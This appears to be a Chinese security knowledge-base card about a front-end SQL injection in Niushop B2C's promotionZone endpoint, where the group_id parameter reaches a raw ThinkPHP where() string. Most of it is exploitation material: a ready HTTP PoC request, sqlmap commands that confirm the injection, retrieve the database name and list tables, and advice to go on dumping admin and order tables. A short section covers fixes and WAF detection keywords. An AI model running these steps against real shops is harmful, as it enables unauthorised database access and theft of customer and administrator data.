---
id: web-generic-sqli-niushop-promotionzone-group-id-find-in-set-where-string
title: Niushop B2C 商城 promotionZone 的 group_id 拼接进 FIND_IN_SET 条件：ThinkPHP where() 字符串条件前台 SQL 注入，sqlmap 直取库表
type: scenario
domain: web
path: web/generic/sqli
technique: niushop-promotion-zone-group-id-find-in-set-where-string-injection
tags:
- php
- thinkphp
- sqli
- where-clause
- find-in-set
- cms
- ecommerce
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1244
  verified_at: '2026-12-14T11:31:08+08:00'
  notes: 已对照原文与12张截图核对：promotionZone 的 group_id 拼入 FIND_IN_SET 条件（img01/02）、service/model/BaseModel::viewPageQuery 透传至 where($condition)（img03-07）、报错回显（img08）、sqlmap 注入确认与 current-db=niushop_b2c、--tables（img09-11）、修复版 addslashes（img12）均一致。原文未给版本区间，versions 未设；无 CVE。与库内同产品 attr_array、order/sort 注入卡为不同入口/参数的不同链，非重复。
url: /docs/web/generic/sqli/web-generic-sqli-niushop-promotionzone-group-id-find-in-set-where-string/
draft: false
kb_aliases:
- Niushop promotionZone 注入
- group_id FIND_IN_SET 注入
- ThinkPHP where 字符串条件注入
- 商城前台 SQL 注入
- Niushop B2C group_id 注入
---

# 一句话结论

Niushop B2C 商城（ThinkPHP 5.0）前台 `/wap/Goods/promotionZone` 接口把 GET 参数 `group_id` 直接拼进字符串条件 `$condition = "FIND_IN_SET('".$group_id."',ng.group_id_array) AND ng.state = 1"`，该字符串沿 Goods 服务 → NsGoodsViewModel → `BaseModel::viewPageQuery` 一路透传，最终作为 `where($condition)` 的原始 SQL 片段执行；`group_id` 无过滤（修复版才加 `addslashes`），带 `X-Requested-With: XMLHttpRequest` 提交 `group_id=*` 即可用 sqlmap 完成注入，枚举当前库与全部表。

# 原理

- **入口拼接**：`Application/wap/Controller/Goods.php::promotionZone()` 中 `$page_index = request()->get('page','1'); $group_id = request()->get('group_id','');`，当 `!empty($group_id)` 时执行 `$condition = "FIND_IN_SET('".$group_id."',ng.group_id_array) AND ng.state = 1";`（否则用数组条件）；随后 `$this->goods->getGoodsList($page_index, PAGESIZE, $condition, '', $group_id)`。
- **多层透传**：`data/service/Goods.php::getGoodsList()` 收到字符串 `$condition`；`empty($condition['ng.category_id'])` 对字符串做非数字下标访问（PHP 5/7 下等价于取首字符）不会进入分类分支，`$condition` 原样传给 `data/model/NsGoodsViewModel.php::getGoodsViewList()` → `getGoodsViewQuery()` → 基类 `data/model/BaseModel.php::viewPageQuery()`。
- **sink 为什么危险**：`viewPageQuery()` 执行 `$viewObj->where($condition)->order($order)->limit(...)->select()`。ThinkPHP 5 的 `where()` 接受字符串时把它当作**原始 SQL 条件片段**拼进 WHERE，不做转义/绑定；攻击者控制字符串即可注入任意 SQL 语法。
- **可利用形态**：注入点在 `FIND_IN_SET('<group_id>', ...)` 的单引号内，`group_id=*` 交给 sqlmap 即可识别布尔/时间盲注与报错注入；接口要求 AJAX（`request()->isAjax()`），带 `X-Requested-With: XMLHttpRequest` 即可匿名访问。
- **修复**：文章修复版在取值处加 `addslashes(request()->get('group_id',''))`（img12 红箭头标注），把单引号转义，使注入串无法闭合字符串——本质上仍是字符串拼接，只是暂时堵住引号；更彻底的修复应改为数组条件/参数绑定或对 group_id 做整数转换。

# 触发条件

- 目标为 Niushop B2C（ThinkPHP 5.0 内核）且 `/index.php?s=/wap/Goods/promotionZone` 可匿名访问（原文未给版本区间）。
- 请求带 `X-Requested-With: XMLHttpRequest`，且 `group_id` 非空（进入字符串条件拼接分支）。
- `group_id` 未做 `addslashes`/整数校验（文章修复前默认行为）。
- 数据库为 MySQL（原文 sqlmap 流程针对 mysql）。

# 利用步骤

1. 构造请求：`GET /index.php?s=/wap/Goods/promotionZone&group_id=*&page=1`，带 AJAX 头与合法会话 Cookie。
2. 保存为 `niushop.txt`，执行 `sqlmap -r niushop.txt --random-agent --batch --dbms "mysql"` 确认注入点。
3. `sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" --current-db` 取当前库（原文环境为 `niushop_b2c`）。
4. `sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" -D niushop_b2c --tables` 枚举数据表，继续 dump 管理员/订单等表。

# PoC

```http
GET /index.php?s=/wap/Goods/promotionZone&group_id=*&page=1 HTTP/1.1
Host: target
User-Agent: Mozilla/5.0
Accept: */*
X-Requested-With: XMLHttpRequest
Referer: http://target/index.php/wap/goods/promotionZone
Cookie: PHPSESSID=...; admin_type=1; workspaceParamSupplier=index%7CGoods
Connection: close
```

```bash
sqlmap -r niushop.txt --random-agent --batch --dbms "mysql"
sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" --current-db
sqlmap -r niushop.txt --random-agent --batch --dbms "mysql" -D niushop_b2c --tables
```

原文 sqlmap 输出显示识别出注入并取到库名 `niushop_b2c`、列出数据表；img08 为报错注入回显（XPATH syntax error）。

# 变体与关联

- 同产品系列（一）：[[web-generic-sqli-niushop-goodssearchlist-order-sort-concat]]——同为 Niushop B2C 前台、同一 `BaseModel::viewPageQuery` 最终 sink，但那条链注入的是 `order`/`sort` 进入 ORDER BY；本卡是 `group_id` 进入 WHERE 的字符串条件，入口/参数/SQL 子句不同。
- ThinkPHP 5 字符串条件注入的通用前提：`where()`/`whereRaw()` 接收用户可控字符串即原始 SQL；审计时搜索 `->where($` 且参数来自请求的调用点。
- 变体：若 `group_id` 被整数化，可尝试其他进入 `$condition` 字符串拼接的字段（如分类、店铺 id）；报错被关闭时改用时间盲注。
- 关联：其他 ThinkPHP 商城前台 SQL 注入卡（列表接口、搜索参数、排序参数）可对照。

# 检测与防御

- 防御：`where()` 只接受数组条件/参数绑定，禁止把请求参数拼进字符串条件；`group_id` 按整数转换或白名单校验；修复版 `addslashes` 仅是临时缓解，应替换为参数化查询。
- 检测：WAF/日志匹配 `group_id` 中出现单引号、括号、`FIND_IN_SET` 之外的 SQL 关键字、`sleep(`、`updatexml`、`extractvalue` 等；sqlmap 对 `promotionZone` 的高频请求。
- 代码审计：追踪 `request()->get/post` 到 `where(`、`order(`、`FIND_IN_SET` 字符串拼接的完整数据流，重点看 service/model 多层透传是否遗漏过滤。
